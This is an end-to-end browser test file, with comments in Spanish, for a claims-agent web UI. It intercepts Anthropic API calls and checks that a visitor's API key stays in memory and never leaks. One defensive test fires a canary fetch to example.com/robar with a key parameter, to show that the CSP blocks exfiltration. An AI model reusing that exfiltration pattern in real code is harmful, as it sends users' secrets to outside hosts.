// Prueba de punta a punta de la UI: Chromium headless por CDP con el motor real compilado (public/build/engine.js).
// Las llamadas a https://api.anthropic.com se interceptan (CDP Fetch) y responden con el guion del caso C2:
// no se usa la API real ni se gastan tokens. Además se verifica a dónde viaja la API key.
// Las grabaciones del bundle se reemplazan por una ficticia de C2 (test/support/replay-fixture.ts).
// No agrega dependencias: usa el WebSocket global de Node y un Chromium ya instalado.
// Se salta si no hay navegador. Ruta propia con CHROME_PATH; si no, se busca en la caché de Playwright.
import assert from 'node:assert/strict';
import { spawn, type ChildProcess } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync } from 'node:fs';
import type { Server } from 'node:http';
import type { AddressInfo } from 'node:net';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, before, test } from 'node:test';
import { build } from 'esbuild';
import { startLocalServer } from '../../src/server/local-server.js';
import { webBuildOptions } from '../../scripts/web-build-options.js';
import { fakeResponse, fakeTextResponse } from '../support/fake-model.js';
import { replayFixturePlugin } from '../support/replay-fixture.js';

function findChrome(): string | null {
  if (process.env.CHROME_PATH) return process.env.CHROME_PATH;
  const playwrightCache = join(homedir(), '.cache', 'ms-playwright');
  if (!existsSync(playwrightCache)) return null;
  const candidates = readdirSync(playwrightCache).flatMap((folder) => [
    join(playwrightCache, folder, 'chrome-headless-shell-linux64', 'chrome-headless-shell'),
    join(playwrightCache, folder, 'chrome-linux64', 'chrome'),
    join(playwrightCache, folder, 'chrome-linux', 'chrome'),
  ]);
  return candidates.find((path) => existsSync(path)) ?? null;
}

const chromePath = findChrome();
const skip = chromePath ? false : 'no se encontró Chromium (define CHROME_PATH)';

// ---------- respuestas falsas de api.anthropic.com (guion de C2) ----------

const VISITOR_API_KEY = 'sk-ant-api03-visitanteDePrueba_1234567890';
const ANTHROPIC_ORIGIN = 'https://api.anthropic.com';

const scriptedResponses = [
  fakeResponse([{ tool: 'consultar_pedido', input: { numero_pedido: 'TA-1002' } }, { tool: 'buscar_politica', input: { tema: 'daños' } }]),
  fakeResponse([{ tool: 'proponer_compensacion', input: { tipo: 'reembolso', monto: 289_900, motivo: 'Licuadora dañada' } }]),
  fakeResponse([{ text: 'Lo siento, **Valentina**. Propuse un reembolso:\n- queda pendiente de revisión' }]),
];
const nextAnthropicResponse = () => scriptedResponses.shift() ?? fakeTextResponse('Con gusto, Valentina.');

/** Peticiones que hizo la página (todas, con sus headers) y las que llegaron a api.anthropic.com. */
const pageRequests: { url: string; headers: Record<string, string>; postData?: string }[] = [];
const anthropicRequests: { url: string; method: string; headers: Record<string, string> }[] = [];
/** Peticiones a api.anthropic.com que el navegador canceló (Detener, u Olvidar la key a mitad de un mensaje). */
const cancelledAnthropicRequests: string[] = [];
const requestUrls = new Map<string, string>();
/** Si es true, el siguiente POST a la API queda sin responder (para probar la cancelación). */
let holdNextAnthropicResponse = false;
let heldAnthropicRequests = 0;

// ---------- cliente CDP mínimo ----------

let server: Server;
let chrome: ChildProcess;
let profileDir: string;
let socket: WebSocket;
let baseUrl: string;
const browserErrors: string[] = [];
const pendingCommands = new Map<number, (result: { result?: { value?: unknown }; exceptionDetails?: unknown }) => void>();
let lastCommandId = 0;

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

function send(method: string, params: object = {}) {
  return new Promise<{ result?: { value?: unknown }; exceptionDetails?: unknown }>((resolve) => {
    const id = ++lastCommandId;
    pendingCommands.set(id, resolve);
    socket.send(JSON.stringify({ id, method, params }));
  });
}

/** Evalúa una expresión en la página y devuelve su valor (JSON). */
async function evaluate<T>(expression: string): Promise<T> {
  const response = await send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true });
  if (response.exceptionDetails) throw new Error(`Error en la página: ${JSON.stringify(response.exceptionDetails)}`);
  return response.result?.value as T;
}

/** Espera a que la expresión sea verdadera (sin sleeps fijos). */
async function waitFor(expression: string, description: string, timeoutMs = 15_000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (await evaluate<boolean>(`Boolean(${expression})`)) return;
    await sleep(50);
  }
  assert.fail(`Tiempo agotado esperando: ${description}`);
}

async function waitForDevToolsPort(): Promise<number> {
  const portFile = join(profileDir, 'DevToolsActivePort');
  for (let attempt = 0; attempt < 100; attempt++) {
    if (existsSync(portFile)) {
      const [port] = readFileSync(portFile, 'utf8').split('\n');
      if (port) return Number(port);
    }
    await sleep(100);
  }
  throw new Error('Chromium no abrió el puerto de depuración');
}

before(async () => {
  if (skip) return;
  await build({ ...webBuildOptions(), logLevel: 'silent', plugins: [replayFixturePlugin] }); // el motor que sirve la UI
  const originalLog = console.log;
  console.log = () => {}; // el banner de arranque no aporta a la prueba
  server = startLocalServer(0);
  await new Promise<void>((resolve) => server.once('listening', resolve));
  console.log = originalLog;
  baseUrl = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;

  profileDir = mkdtempSync(join(tmpdir(), 'ta-e2e-'));
  // --disable-web-security solo apaga CORS (la respuesta falsa de api.anthropic.com no pasa por un preflight real).
  // La CSP sigue activa, y es lo que se prueba al final.
  const flags = ['--headless', '--no-sandbox', '--disable-web-security', '--remote-debugging-port=0', `--user-data-dir=${profileDir}`];
  chrome = spawn(chromePath!, [...flags, 'about:blank'], {
    stdio: 'ignore',
  });
  const devToolsPort = await waitForDevToolsPort();
  const targets = (await (await fetch(`http://127.0.0.1:${devToolsPort}/json`)).json()) as { type: string; webSocketDebuggerUrl: string }[];
  socket = new WebSocket(targets.find((target) => target.type === 'page')!.webSocketDebuggerUrl);
  await new Promise((resolve) => socket.addEventListener('open', resolve));

  socket.addEventListener('message', (message) => {
    const data = JSON.parse(String(message.data));
    if (data.id) pendingCommands.get(data.id)?.(data.result ?? {});
    if (data.method === 'Runtime.exceptionThrown') browserErrors.push(data.params.exceptionDetails.exception?.description ?? data.params.exceptionDetails.text);
    if (data.method === 'Runtime.consoleAPICalled' && data.params.type === 'error') browserErrors.push(JSON.stringify(data.params.args));
    if (data.method === 'Log.entryAdded' && data.params.entry.level === 'error') browserErrors.push(data.params.entry.text);
    if (data.method === 'Network.requestWillBeSent') {
      const { url, headers, postData } = data.params.request;
      pageRequests.push({ url, headers, postData });
      requestUrls.set(data.params.requestId, url);
    }
    if (data.method === 'Network.loadingFailed' && data.params.canceled) {
      const url = requestUrls.get(data.params.requestId) ?? '';
      if (url.startsWith(ANTHROPIC_ORIGIN)) cancelledAnthropicRequests.push(url);
    }
    if (data.method === 'Fetch.requestPaused') void answerAnthropic(data.params);
  });
  await send('Runtime.enable');
  await send('Log.enable');
  await send('Network.enable');
  await send('Fetch.enable', { patterns: [{ urlPattern: `${ANTHROPIC_ORIGIN}/*` }] });
  await send('Page.enable');
  await send('Page.navigate', { url: `${baseUrl}/` });
});

after(async () => {
  if (skip) return;
  socket?.close();
  if (chrome && chrome.exitCode === null) {
    const exited = new Promise((resolve) => chrome.once('exit', resolve));
    chrome.kill();
    await exited;
  }
  server?.close();
  rmSync(profileDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
});

/** Responde en lugar de api.anthropic.com con la siguiente respuesta del guion. */
async function answerAnthropic(params: { requestId: string; request: { url: string; method: string; headers: Record<string, string> } }) {
  const { requestId, request } = params;
  anthropicRequests.push({ url: request.url, method: request.method, headers: request.headers });
  if (request.method === 'POST' && holdNextAnthropicResponse) {
    holdNextAnthropicResponse = false;
    heldAnthropicRequests++;
    return; // sin respuesta: la petición queda en vuelo hasta que la página la cancele
  }
  const body = request.method === 'OPTIONS' ? '' : JSON.stringify(nextAnthropicResponse());
  await send('Fetch.fulfillRequest', {
    requestId,
    responseCode: request.method === 'OPTIONS' ? 204 : 200,
    responseHeaders: [
      { name: 'content-type', value: 'application/json' },
      { name: 'access-control-allow-origin', value: '*' },
      { name: 'access-control-allow-headers', value: '*' },
    ],
    body: Buffer.from(body).toString('base64'),
  });
}

/** Busca un header sin importar mayúsculas. */
const headerValue = (headers: Record<string, string>, name: string) =>
  Object.entries(headers).find(([key]) => key.toLowerCase() === name)?.[1];

// Va primero: los demás tests asumen la bienvenida cerrada.
test('al entrar se abre la bienvenida en 3 pasos con el diagrama; se cierra, no vuelve a salir y se reabre', { skip }, async () => {
  await waitFor(`document.querySelector('#intro-dialog')?.open`, 'la bienvenida abierta');
  const intro = await evaluate<Record<string, unknown>>(`({
    step: document.querySelector('#intro-dialog').dataset.step,
    text: document.querySelector('#intro-dialog').textContent,
    hasDiagram: Boolean(document.querySelector('#intro-dialog svg.intro-diagram')),
    source: document.querySelector('#intro-source').textContent,
  })`);
  assert.equal(intro.step, '1');
  assert.match(String(intro.text), /tu propia API key/);
  assert.match(String(intro.text), /api\.anthropic\.com/);
  assert.equal(intro.hasDiagram, true);
  assert.match(String(intro.source), /github\.com\/hecto932\/agente-reclamos-ts/);

  await evaluate(`document.querySelector('#intro-next-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#intro-dialog').dataset.step`), '2');
  await evaluate(`document.querySelector('#intro-next-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#intro-progress').textContent`), 'Paso 3 de 3');

  await evaluate(`document.querySelector('#intro-accept-button').click()`);
  // El evento 'close' del <dialog> llega en una tarea aparte.
  await waitFor(`sessionStorage.getItem('ta.intro_seen')`, 'la bienvenida marcada como vista');
  const accepted = await evaluate<Record<string, unknown>>(`({
    open: document.querySelector('#intro-dialog').open,
    seen: sessionStorage.getItem('ta.intro_seen'),
    drawerOpen: document.querySelector('#drawer').open,
    keyTabActive: document.querySelector('#tab-key').classList.contains('active'),
    focused: document.activeElement?.id,
  })`);
  assert.deepEqual(accepted, { open: false, seen: '1', drawerOpen: true, keyTabActive: true, focused: 'api-key-input' });
  await evaluate(`document.querySelector('#drawer-close-button').click()`);

  await evaluate(`document.querySelector('#intro-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#intro-dialog').open`), true, 'se reabre con ¿Cómo funciona?');
  assert.equal(await evaluate(`document.querySelector('#intro-dialog').dataset.step`), '1', 'vuelve al paso 1');
  await evaluate(`document.querySelector('#intro-close-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#intro-dialog').open`), false);
});

test('la UI carga la configuración, los clientes, los ejemplos y los datos simulados', { skip }, async () => {
  await waitFor(`document.querySelectorAll('#test-case-list .case-card').length === 8`, 'la galería de ejemplos');
  const loaded = await evaluate<Record<string, unknown>>(`({
    chips: document.querySelector('#config-chips').textContent,
    customers: document.querySelectorAll('#customer-select option').length,
    maxIterationsLimit: document.querySelector('#max-iterations-input').max,
    permissionBadges: [...document.querySelectorAll('#mock-data .badge.permission')].map((badge) => badge.textContent),
    replayButtons: [...document.querySelectorAll('#test-case-list [data-action="replay"]')].map((button) => button.dataset.case),
    groups: document.querySelectorAll('#test-case-list .example-group').length,
    phase: document.querySelector('#loop-diagram').dataset.phase,
  })`);
  assert.equal(loaded.customers, 3);
  assert.equal(loaded.maxIterationsLimit, '20');
  assert.match(String(loaded.chips), /claude-/);
  assert.ok((loaded.permissionBadges as string[]).includes('aprobación humana'));
  assert.deepEqual(loaded.replayButtons, ['C2'], 'solo C2 tiene grabación (la ficticia)');
  assert.equal(loaded.groups, 3, 'normales, límite y adversarios');
  assert.equal(loaded.phase, 'idle');
});

test('sin key, la grabación de C2 se reproduce paso a paso: avanza, retrocede, narra y no llama a la API', { skip }, async () => {
  const requestsBefore = anthropicRequests.length;
  await evaluate(`document.querySelector('#examples-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#examples-dialog').open`), true);
  await evaluate(`document.querySelector('[data-test-case="C2"] [data-action="replay"]').click()`);
  await waitFor(`document.querySelector('#player').dataset.mode === 'replay'`, 'el modo grabación');
  // Se pausa la reproducción automática y se avanza a mano.
  await evaluate(`document.querySelector('#player-play-button').click()`);
  const start = await evaluate<Record<string, unknown>>(`({
    examplesOpen: document.querySelector('#examples-dialog').open,
    counter: document.querySelector('#player-counter').textContent,
    composerDisabled: document.querySelector('#message-input').disabled,
  })`);
  assert.equal(start.examplesOpen, false);
  assert.equal(start.composerDisabled, true, 'en una grabación no se escribe');

  await evaluate(`document.querySelector('#player-next-button').click()`);
  await waitFor(`document.querySelector('#messages .message.customer')`, 'el mensaje del cliente en el chat');
  await evaluate(`document.querySelector('#player-next-button').click()`);
  const afterDecide = await evaluate<Record<string, unknown>>(`({
    phase: document.querySelector('#loop-diagram').dataset.phase,
    narrationKind: document.querySelector('#narration').dataset.kind,
    narration: document.querySelector('#narration-text').textContent,
  })`);
  assert.equal(afterDecide.phase, 'decide');
  assert.equal(afterDecide.narrationKind, 'decide');
  assert.match(String(afterDecide.narration), /consultar_pedido/);

  // Hasta el final con la flecha → del teclado.
  for (let press = 0; press < 20; press++) {
    await evaluate(`document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowRight', bubbles: true }))`);
  }
  await waitFor(`document.querySelector('#flow .evaluation')`, 'la evaluación grabada');
  const end = await evaluate<Record<string, unknown>>(`({
    counter: document.querySelector('#player-counter').textContent,
    iterations: document.querySelectorAll('#flow .flow-step.iteration').length,
    executedTools: [...document.querySelectorAll('#flow .flow-step.execute .tool-name')].map((name) => name.textContent),
    evaluationTitle: document.querySelector('#flow .evaluation h3')?.textContent,
    chatRoles: [...document.querySelectorAll('#messages .message')].map((message) => message.classList[1]),
    queueCount: document.querySelector('#queue-count').textContent,
    nextDisabled: document.querySelector('#player-next-button').disabled,
  })`);
  assert.match(String(end.counter), /^Paso (\d+) de \1$/);
  assert.equal(end.iterations, 3);
  assert.deepEqual(end.executedTools, ['consultar_pedido', 'buscar_politica', 'proponer_compensacion']);
  assert.match(String(end.evaluationTitle), /APROBADO/);
  assert.deepEqual(end.chatRoles, ['system', 'customer', 'agent']);
  assert.equal(end.queueCount, '1');
  assert.equal(end.nextDisabled, true);

  // Retroceder quita el último paso y la evaluación.
  await evaluate(`document.querySelector('#player-back-button').click()`);
  assert.equal(await evaluate(`Boolean(document.querySelector('#flow .evaluation'))`), false);
  await evaluate(`document.querySelector('#player-restart-button').click()`);
  assert.equal(await evaluate(`document.querySelectorAll('#flow .flow-step').length`), 0, 'al inicio no hay pasos');

  await evaluate(`document.querySelector('#player-exit-button').click()`);
  assert.equal(await evaluate(`document.querySelector('#player').dataset.mode`), 'idle');
  assert.equal(await evaluate(`Boolean(document.querySelector('#chat-empty'))`), true, 'vuelven las instrucciones de inicio');
  assert.equal(anthropicRequests.length, requestsBefore, 'la grabación no llamó a api.anthropic.com');
});

test('sin key, la pestaña de la key pide la del visitante; al ponerla queda solo en memoria: ni en el almacenamiento ni en el DOM', { skip }, async () => {
  await evaluate(`document.querySelector('#key-status-button').click()`);
  const before = await evaluate<Record<string, unknown>>(`({
    drawerOpen: document.querySelector('#drawer').open,
    keyTabActive: document.querySelector('#tab-key').classList.contains('active'),
    chip: document.querySelector('#key-status-button').dataset.state,
    status: document.querySelector('#active-key-status').textContent,
    source: document.querySelector('#deployed-source').textContent,
  })`);
  assert.equal(before.drawerOpen, true);
  assert.equal(before.keyTabActive, true);
  assert.equal(before.chip, 'missing');
  assert.match(String(before.status), /Sin key/);
  assert.match(String(before.source), /github\.com\/hecto932\/agente-reclamos-ts/);

  // Un formato inválido se explica en línea (sin alert()).
  await evaluate(`(() => {
    const input = document.querySelector('#api-key-input');
    input.value = 'no-es-una-key';
    input.dispatchEvent(new Event('input'));
    document.querySelector('#key-risks-checkbox').click();
    document.querySelector('#use-key-button').click();
  })()`);
  assert.match(await evaluate<string>(`document.querySelector('#key-error').textContent`), /sk-ant-/);

  await evaluate(`(() => {
    const input = document.querySelector('#api-key-input');
    input.value = '${VISITOR_API_KEY}';
    input.dispatchEvent(new Event('input'));
    document.querySelector('#use-key-button').click();
  })()`);
  await waitFor(`document.querySelector('#active-key-status').textContent.includes('Key activa')`, 'la key activa');
  const stored = await evaluate<Record<string, unknown>>(`({
    session: JSON.stringify(sessionStorage),
    local: JSON.stringify(localStorage),
    cookies: document.cookie,
    input: document.querySelector('#api-key-input').value,
    keyInDom: document.documentElement.outerHTML.includes('${VISITOR_API_KEY}'),
    status: document.querySelector('#active-key-status').textContent,
    chips: document.querySelector('#config-chips').textContent,
    chip: document.querySelector('#key-status-button').dataset.state,
    errorHidden: document.querySelector('#key-error').hidden,
  })`);
  assert.ok(!String(stored.session).includes('sk-ant-'), 'no va a sessionStorage: no queda en disco ni vuelve al restaurar la pestaña');
  assert.ok(!String(stored.local).includes('sk-ant-'), 'nunca va a localStorage');
  assert.equal(stored.cookies, '');
  assert.equal(stored.input, '', 'el campo se vacía al aceptar la key');
  assert.equal(stored.keyInDom, false, 'la key completa no queda escrita en ninguna parte de la página');
  assert.match(String(stored.status), new RegExp(`sk-ant-…${VISITOR_API_KEY.slice(-4)}$`), 'solo se muestran los últimos 4 caracteres');
  assert.match(String(stored.chips), /api\.anthropic\.com/);
  assert.equal(stored.chip, 'active');
  assert.equal(stored.errorHidden, true);
  await evaluate(`document.querySelector('#drawer-close-button').click()`);
});

test('el caso C2 en vivo: flujo animado, registro, cola, memoria, medidores y evaluación aprobada', { skip }, async () => {
  await evaluate(`document.querySelector('[data-test-case="C2"] [data-action="live"]').click()`);
  await waitFor(`document.querySelector('#message-input').value.includes('TA-1002')`, 'el mensaje del caso en el compositor');
  assert.equal(await evaluate(`document.querySelector('#player').dataset.mode`), 'live');
  await evaluate(`document.querySelector('#send-button').click()`);
  await waitFor(`document.querySelector('#flow .evaluation')`, 'la evaluación del caso');

  const turn = await evaluate<Record<string, unknown>>(`({
    chatRoles: [...document.querySelectorAll('#messages .message')].map((message) => message.classList[1]),
    agentHtml: document.querySelector('#messages .message.agent:last-child')?.innerHTML ?? '',
    iterations: document.querySelectorAll('#flow .flow-step.iteration').length,
    executedTools: [...document.querySelectorAll('#flow .flow-step.execute .tool-name')].map((name) => name.textContent),
    evaluationTitle: document.querySelector('#flow .evaluation h3')?.textContent,
    logRows: document.querySelectorAll('#log-rows tr').length,
    logCount: document.querySelector('#log-count').textContent,
    queueCount: document.querySelector('#queue-count').textContent,
    queueTitle: document.querySelector('#queue .card .card-title')?.textContent,
    memory: [...document.querySelectorAll('#memory .chip-list')].map((list) => list.textContent).join(' '),
    iterationMeter: document.querySelector('#iteration-meter-text').textContent,
    caseResult: document.querySelector('[data-test-case="C2"] .case-result')?.className,
    phase: document.querySelector('#loop-diagram').dataset.phase,
    narration: document.querySelector('#narration-text').textContent,
  })`);

  assert.deepEqual(turn.chatRoles, ['system', 'customer', 'agent'], 'aviso de sesión nueva, mensaje del cliente y respuesta');
  assert.match(String(turn.agentHtml), /<strong>Valentina<\/strong>/, 'la respuesta se muestra con markdown');
  assert.equal(turn.iterations, 3);
  assert.deepEqual(turn.executedTools, ['consultar_pedido', 'buscar_politica', 'proponer_compensacion']);
  assert.match(String(turn.evaluationTitle), /APROBADO/);
  assert.equal(turn.logRows, 3);
  assert.equal(turn.logCount, '3');
  assert.equal(turn.queueCount, '1');
  assert.match(String(turn.queueTitle), /P-0001/);
  assert.match(String(turn.memory), /TA-1002/);
  assert.match(String(turn.iterationMeter), /^3 \/ /);
  assert.match(String(turn.caseResult), /passed/);
  assert.equal(turn.phase, 'answer');
  assert.match(String(turn.narration), /aprobado/);
});

test('un segundo mensaje agrega filas al registro sin recrear la tabla y el historial se carga', { skip }, async () => {
  await evaluate(`window.__logBody = document.querySelector('#log-rows');
    document.querySelector('#message-input').value = 'gracias';
    document.querySelector('#send-button').click()`);
  await waitFor(`document.querySelectorAll('#messages .message.agent').length === 2`, 'la segunda respuesta');
  assert.equal(await evaluate(`window.__logBody === document.querySelector('#log-rows')`), true);

  await evaluate(`document.querySelector('#load-history-button').click()`);
  await waitFor(`document.querySelector('#history pre')`, 'el historial');
  const history = await evaluate<string>(`document.querySelector('#history pre').textContent`);
  assert.match(history, /gracias/);
});

test('la key solo viajó a api.anthropic.com: ninguna petición al sitio la lleva', { skip }, () => {
  const messageCalls = anthropicRequests.filter((request) => request.method === 'POST');
  assert.equal(messageCalls.length, 4, '3 vueltas de C2 + 1 del segundo mensaje');
  for (const request of messageCalls) {
    assert.equal(request.url, `${ANTHROPIC_ORIGIN}/v1/messages`);
    assert.equal(headerValue(request.headers, 'authorization'), `Bearer ${VISITOR_API_KEY}`);
    assert.equal(headerValue(request.headers, 'anthropic-dangerous-direct-browser-access'), 'true');
  }

  const siteRequests = pageRequests.filter((request) => request.url.startsWith(baseUrl)).map((request) => new URL(request.url).pathname);
  assert.ok(siteRequests.includes('/build/engine.js'), 'se registraron las peticiones al sitio (la comprobación no está vacía)');
  for (const request of pageRequests) {
    const origin = new URL(request.url).origin;
    assert.ok([baseUrl, ANTHROPIC_ORIGIN].includes(origin), `petición a un origen inesperado: ${request.url}`);
    if (origin === baseUrl) {
      const everything = JSON.stringify(request);
      assert.ok(!everything.includes('sk-ant-'), `la key apareció en una petición al sitio: ${request.url}`);
      assert.ok(!new URL(request.url).pathname.startsWith('/api'), `la UI llamó a una API propia: ${request.url}`);
    }
  }
});

test('paso a paso en vivo: el agente no vuelve a llamar a Claude hasta que la persona avanza', { skip }, async () => {
  scriptedResponses.push(
    fakeResponse([{ tool: 'consultar_pedido', input: { numero_pedido: 'TA-1001' } }]),
    fakeTextResponse('Tu pedido TA-1001 llega el 4 de diciembre.'),
  );
  const postCount = () => anthropicRequests.filter((request) => request.method === 'POST').length;
  await evaluate(`document.querySelector('#step-mode-toggle').click()`);
  await evaluate(`document.querySelector('[data-test-case="C1"] [data-action="live"]').click()`);
  assert.equal(await evaluate(`document.querySelector('#player').dataset.mode`), 'live-step');
  const postsBefore = postCount();
  await evaluate(`document.querySelector('#send-button').click()`);

  // Primera vuelta: el mensaje se ve solo; lo demás espera a "Siguiente paso".
  await waitFor(`document.querySelector('#player-next-label').textContent === 'Siguiente paso'`, 'pasos pendientes');
  const nextLabel = () => evaluate<string>(`document.querySelector('#player-next-label').textContent`);
  const clickNext = () => evaluate(`document.querySelector('#player-next-button').click()`);
  while ((await nextLabel()) === 'Siguiente paso') await clickNext();
  await waitFor(`document.querySelector('#player-next-label').textContent.startsWith('Siguiente vuelta')`, 'el agente esperando la siguiente vuelta');
  assert.equal(postCount(), postsBefore + 1, 'solo la primera llamada a Claude: el agente está en pausa');
  assert.equal(await evaluate(`document.querySelectorAll('#flow .flow-step.execute').length`), 1);

  await clickNext(); // libera la vuelta 2
  await waitFor(`document.querySelector('#player-next-label').textContent === 'Siguiente paso'`, 'la vuelta 2 recibida');
  assert.equal(postCount(), postsBefore + 2);
  while ((await nextLabel()) === 'Siguiente paso') await clickNext();
  await waitFor(`document.querySelector('#player-next-label').textContent === 'Fin del turno'`, 'el fin del turno');
  assert.equal(await evaluate(`document.querySelectorAll('#messages .message.agent').length`), 1);
  await evaluate(`document.querySelector('#step-mode-toggle').click()`);
});

// ---------- Protecciones de la key durante la conversación ----------

const postCount = () => anthropicRequests.filter((request) => request.method === 'POST').length;
const chatText = () => evaluate<string>(`document.querySelector('#messages').textContent`);
const historyLength = () =>
  evaluate<number>(`(async () => {
    const [{ engine }, { appState }] = await Promise.all([import('/js/agent.js'), import('/js/state.js')]);
    return engine.getHistory(appState.session.session_id).length;
  })()`);
const typeAndSend = (text: string) =>
  evaluate(`(() => {
    document.querySelector('#message-input').value = ${JSON.stringify(text)};
    document.querySelector('#send-button').click();
  })()`);
/** Espera (del lado de Node) a que una condición se cumpla. */
async function waitUntil(condition: () => boolean, description: string, timeoutMs = 15_000) {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    if (condition()) return;
    await sleep(25);
  }
  assert.fail(`Tiempo agotado esperando: ${description}`);
}

test('una API key pegada por error en el chat no se envía ni se dibuja', { skip }, async () => {
  const postsBefore = postCount();
  const historyBefore = await historyLength();
  await typeAndSend('mi key es sk-ant-api03-pegadaPorError_1234567890, ¿me ayudas?');
  await waitFor(`document.querySelector('#messages').textContent.includes('parece contener una API key')`, 'el aviso');
  assert.ok(!(await chatText()).includes('pegadaPorError'), 'la key no llega a verse en el chat');
  assert.equal(await evaluate(`document.querySelector('#message-input').value`), '', 'ni queda en el campo');
  assert.equal(postCount(), postsBefore, 'no se llamó a la API');
  assert.equal(await historyLength(), historyBefore);
  assert.equal(await evaluate(`document.querySelector('#send-button').hidden`), false);
});

test('Detener corta la llamada a Claude en vuelo y deshace el mensaje', { skip }, async () => {
  const historyBefore = await historyLength();
  const cancelledBefore = cancelledAnthropicRequests.length;
  const heldBefore = heldAnthropicRequests;
  holdNextAnthropicResponse = true;
  await typeAndSend('¿sigues ahí?');
  await waitUntil(() => heldAnthropicRequests === heldBefore + 1, 'la petición en vuelo');
  assert.deepEqual(await evaluate(`[document.querySelector('#send-button').hidden, document.querySelector('#stop-button').hidden]`), [true, false]);

  await evaluate(`document.querySelector('#stop-button').click()`);
  await waitFor(`document.querySelector('#messages').textContent.includes('Turno cancelado')`, 'el aviso de cancelación');
  await waitUntil(() => cancelledAnthropicRequests.length === cancelledBefore + 1, 'la petición cancelada en la red');
  assert.deepEqual(await evaluate(`[document.querySelector('#send-button').hidden, document.querySelector('#stop-button').hidden]`), [false, true]);
  assert.equal(await historyLength(), historyBefore, 'el turno cancelado no queda en el historial');
});

test('Olvidar la key a mitad de un mensaje corta la llamada y la key deja de estar', { skip }, async () => {
  const cancelledBefore = cancelledAnthropicRequests.length;
  const heldBefore = heldAnthropicRequests;
  holdNextAnthropicResponse = true;
  await typeAndSend('otra pregunta');
  await waitUntil(() => heldAnthropicRequests === heldBefore + 1, 'la petición en vuelo');

  await evaluate(`(() => {
    document.querySelector('#key-status-button').click();
    document.querySelector('#forget-key-button').click();
  })()`);
  await waitUntil(() => cancelledAnthropicRequests.length === cancelledBefore + 1, 'la petición cancelada en la red');
  await waitFor(`document.querySelector('#key-status-button').dataset.state === 'missing'`, 'el chip sin key');
  await waitFor(`document.querySelector('#stop-button').hidden`, 'el fin del turno');
  assert.match(await evaluate<string>(`document.querySelector('#active-key-status').textContent`), /Sin key/);
  await evaluate(`document.querySelector('#drawer-close-button').click()`);

  // Sin key, un mensaje nuevo no sale del navegador.
  const postsBefore = postCount();
  await typeAndSend('¿hola?');
  await waitFor(`document.querySelector('#drawer').open`, 'el panel de la key abierto');
  await sleep(100);
  assert.equal(postCount(), postsBefore);
  await evaluate(`document.querySelector('#drawer-close-button').click()`);
});

test('la página no registró errores en la consola (incluida la CSP)', { skip }, () => {
  assert.deepEqual(browserErrors, []);
});

test('la CSP bloquea mandar datos a cualquier otro sitio', { skip }, async () => {
  const result = await evaluate<{ fetch: string; violation: string | null }>(`(async () => {
    let violation = null;
    document.addEventListener('securitypolicyviolation', (event) => (violation = event.violatedDirective + ' ' + event.blockedURI), { once: true });
    const outcome = await fetch('https://example.com/robar?key=valor-canario')
      .then(() => 'enviado', () => 'bloqueado');
    await new Promise((resolve) => setTimeout(resolve, 50));
    return { fetch: outcome, violation };
  })()`);
  assert.equal(result.fetch, 'bloqueado');
  assert.match(String(result.violation), /^connect-src https:\/\/example\.com/);
});

test('al recargar la página la key no vuelve: hay que ponerla de nuevo', { skip }, async () => {
  await evaluate(`(() => {
    document.querySelector('#key-status-button').click();
    const input = document.querySelector('#api-key-input');
    input.value = '${VISITOR_API_KEY}';
    input.dispatchEvent(new Event('input'));
    if (!document.querySelector('#key-risks-checkbox').checked) document.querySelector('#key-risks-checkbox').click();
    document.querySelector('#use-key-button').click();
  })()`);
  await waitFor(`document.querySelector('#key-status-button').dataset.state === 'active'`, 'la key activa');

  await send('Page.reload');
  await waitFor(`document.readyState === 'complete' && document.querySelector('#config-chips')?.textContent.includes('modelo')`, 'la página recargada');
  const after = await evaluate<Record<string, unknown>>(`({
    chip: document.querySelector('#key-status-button').dataset.state,
    storage: JSON.stringify(sessionStorage) + JSON.stringify(localStorage),
    keyInDom: document.documentElement.outerHTML.includes('${VISITOR_API_KEY}'),
  })`);
  assert.equal(after.chip, 'missing');
  assert.ok(!String(after.storage).includes('sk-ant-'));
  assert.equal(after.keyInDom, false);
});
